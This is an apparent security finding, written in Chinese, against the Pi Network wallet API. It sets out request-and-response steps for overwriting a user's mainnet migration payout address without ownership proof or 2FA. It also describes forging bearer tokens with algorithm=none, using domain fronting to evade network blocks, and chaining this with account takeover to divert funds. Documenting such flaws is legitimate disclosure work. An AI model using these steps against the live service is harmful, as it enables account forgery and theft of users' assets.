# 端点
POST https://api.minepi.com/api/wallets/{publicKey}/confirm   body: {}   header: Authorization: Bearer <scope=full_access 用户 token>

# 前置
任意自建 full_access Pi Bearer（可由 POST /api/users/apple 验签缺失自签，algorithm=none + 任意 sub，见 finding #19941）。
网络：本机出口对 SNI=api.minepi.com 做 TLS 重置，需域前置 <LB_IP>:443 + SNI=<任意未封域名> + Host: api.minepi.com；或直连 socialchain.app/api。

# 复现顺序（每步都可单独作判据）
1) GET /api/wallets/status                     → {"created":false,"confirmed_address":null}
2) POST /api/wallets/<G>/confirm  body {}      → 200 {"confirmed":true,"two_factor_verified":false}
3) GET /api/wallets/status                     → {"created":true,"confirmed_address":"<G>"}
4) POST /api/wallets/<G2>/confirm body {}      → 200，status 立即变为 <G2>（可任意覆盖切换）
5) 用另一账号 confirm 同一 <G2>                 → 仍 200，各自 status 均为 <G2>（无全局唯一/无归属占位）
6) GET /api/mainnet_checklist                  → wallet_confirmed:"checked" 而 wallet_2fa_verified:"unchecked"
                                                 （migrate_to_mainnet:not_started, kyc_accepted/kyc_submitted/lockup_decided/token_acknowledgement_signed 均 unchecked）

# 语义
confirmed_address 即前端 mainnet_balance.checklist.confirm_wallet.confirmed_wallet（主网迁移推送目的地址）；
前端无触发 push 的 API，push 由服务端在 KYC/lockup 通过后执行。

# 资金面边界（阴性控制）
- 自建账号 GET /mainnet_balance 全 0，pushed_wallet_address null；/mainnet_balance/mainnet_push has_pushed_to_mainnet:false
- POST /wallets/{G}/fasttracked_wallet {} → 403 {"error":"fasttracked_kyc_eligible"}（需 KYC）
- POST /post_migration_lockups amount=-1/0/1e-7/"1"、duration=0 → 400 invalid_lockup_amount（金额/时长校验严格，无符号或精度绕过；闸门是可迁移余额为 0）
- wallet_protection/* 全 403 feature_not_enabled；/payments/offchain_payment_memo 400 unauthorized

# 风险组合
与任意建号/抢占账号链（#19941 / #20437）叠加：取得有资产账号会话后可静默把迁移收款地址改为验证者地址，在服务端执行 mainnet push 时改道资金。无余额自建账号无法演示实际位移。

# 与其他条目的边界
- 本条 = confirm/目的地址写入（高危，直接决定迁移收款方）。
- minepi-api-wallets-bind-no-ownership-proof（id 1042）= POST /api/wallets 绑定任意 G 地址，仅账号内唯一，严重度低；两者是不同端点，不要混用。